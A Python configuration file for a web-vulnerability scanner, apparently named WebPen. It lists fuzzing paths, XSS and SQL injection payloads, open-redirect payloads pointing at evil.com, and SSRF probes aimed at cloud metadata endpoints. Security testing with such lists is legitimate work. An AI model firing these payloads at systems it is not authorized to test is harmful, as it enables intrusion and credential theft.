"""
Configuration, constants, and wordlists for WebPen.
"""

import os

# ── AI ──────────────────────────────────────────────────────────────────────
OPENAI_API_KEY = os.getenv("OPENAI_API_KEY", "")
OPENAI_MODEL   = "gpt-4o"

# ── HTTP ─────────────────────────────────────────────────────────────────────
DEFAULT_TIMEOUT    = 8       # seconds per request
DEFAULT_THREADS    = 20      # parallel workers
DEFAULT_USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/124.0 Safari/537.36"
)

# ── Fuzzing wordlists ────────────────────────────────────────────────────────
DIR_WORDLIST = [
    "admin", "login", "dashboard", "api", "api/v1", "api/v2",
    "upload", "uploads", "backup", "backups", "config", "configuration",
    ".git", ".env", ".htaccess", "robots.txt", "sitemap.xml",
    "wp-admin", "wp-login.php", "wp-config.php",
    "phpmyadmin", "phpinfo.php",
    "console", "actuator", "actuator/env", "actuator/health",
    "graphql", "graphiql", "__graphql",
    "swagger", "swagger-ui", "swagger.json", "openapi.json",
    "static", "assets", "js", "css", "images",
    "test", "dev", "staging", "old", "bak",
    "user", "users", "account", "accounts", "profile",
    "search", "register", "signup", "logout", "reset",
    "debug", "trace", "metrics", "status", "health", "ping",
    "download", "file", "files", "documents",
]

# ── XSS payloads ────────────────────────────────────────────────────────────
XSS_PAYLOADS = [
    '<script>alert("XSS")</script>',
    '"><script>alert(1)</script>',
    "'><img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(document.domain)>",
    "javascript:alert(1)",
    '"><svg onload=alert(1)>',
    '{{7*7}}',          # template injection probe
    '${7*7}',
    '<details open ontoggle=alert(1)>',
]

# ── SQLi payloads ────────────────────────────────────────────────────────────
SQLI_PAYLOADS = [
    "'",
    "''",
    "' OR '1'='1",
    "' OR '1'='1'--",
    "' OR 1=1--",
    "1' ORDER BY 1--",
    "1' ORDER BY 100--",
    "1 UNION SELECT NULL--",
    "' AND SLEEP(3)--",
    "1; WAITFOR DELAY '0:0:3'--",
    "' AND (SELECT * FROM (SELECT(SLEEP(3)))a)--",
]

# ── Error signatures ─────────────────────────────────────────────────────────
SQLI_ERRORS = [
    "sql syntax", "mysql_fetch", "ora-", "pg_query",
    "sqlite_", "mssql_", "odbc_", "microsoft ole db",
    "unclosed quotation", "syntax error", "division by zero",
    "you have an error in your sql", "warning: mysql",
    "invalid query", "supplied argument is not a valid mysql",
    "column count doesn't match", "table or view not found",
]

# ── Open redirect ────────────────────────────────────────────────────────────
REDIRECT_PARAMS = ["url", "redirect", "next", "return", "goto", "target", "redir", "return_url"]
REDIRECT_PAYLOADS = [
    "https://evil.com",
    "//evil.com",
    "/\\evil.com",
    "https://evil.com/%2F..",
]

# ── SSRF payloads ────────────────────────────────────────────────────────────
SSRF_PARAMS = ["url", "uri", "endpoint", "host", "src", "source", "fetch", "load", "proxy"]
SSRF_PAYLOADS = [
    "http://169.254.169.254/latest/meta-data/",
    "http://127.0.0.1/",
    "http://localhost/",
    "http://[::1]/",
    "http://0.0.0.0/",
    "http://metadata.google.internal/computeMetadata/v1/",
]

# ── Security headers ─────────────────────────────────────────────────────────
SECURITY_HEADERS = [
    "Strict-Transport-Security",
    "Content-Security-Policy",
    "X-Frame-Options",
    "X-Content-Type-Options",
    "Referrer-Policy",
    "Permissions-Policy",
    "X-XSS-Protection",
]

# ── Tech fingerprints ────────────────────────────────────────────────────────
TECH_SIGNATURES = {
    "WordPress":   ["wp-content", "wp-includes", "wp-json"],
    "Drupal":      ["sites/default", "drupal.js", "Drupal.settings"],
    "Joomla":      ["joomla", "/components/com_"],
    "Laravel":     ["laravel_session", "XSRF-TOKEN"],
    "Django":      ["csrfmiddlewaretoken", "Django"],
    "Rails":       ["_rails_session", "X-Runtime"],
    "Spring":      ["JSESSIONID", "spring"],
    "Express.js":  ["X-Powered-By: Express"],
    "Next.js":     ["__NEXT_DATA__", "_next/"],
    "React":       ["__reactFiber", "_reactRootContainer"],
    "Angular":     ["ng-version", "ng-app"],
    "Vue.js":      ["__vue__", "data-v-"],
    "GraphQL":     ["application/graphql", "__typename"],
    "nginx":       ["server: nginx"],
    "Apache":      ["server: apache"],
    "IIS":         ["server: microsoft-iis", "X-Powered-By: ASP.NET"],
    "PHP":         ["X-Powered-By: PHP", ".php"],
    "ASP.NET":     ["__VIEWSTATE", "ASP.NET_SessionId"],
    "Tomcat":      ["JSESSIONID", "Apache Tomcat"],
}
